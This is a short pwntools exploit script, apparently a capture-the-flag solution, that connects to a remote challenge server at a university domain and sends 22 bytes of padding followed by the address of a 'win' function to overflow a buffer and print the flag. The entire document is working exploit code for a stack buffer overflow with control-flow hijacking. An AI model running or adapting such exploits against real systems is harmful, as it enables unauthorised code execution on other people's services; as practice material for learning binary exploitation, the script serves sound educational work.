from pwn import *

SERVER = "mustard.stt.rnl.tecnico.ulisboa.pt"
PORT = 25154

# Connect to the server
conn = remote(SERVER, PORT)

win_addr = 0x80486f1

# Build payload
padding = b'A' * 22
payload = padding + p32(win_addr)

# Send the payload
conn.sendline(payload)

# Receive the flag
print(conn.recvall())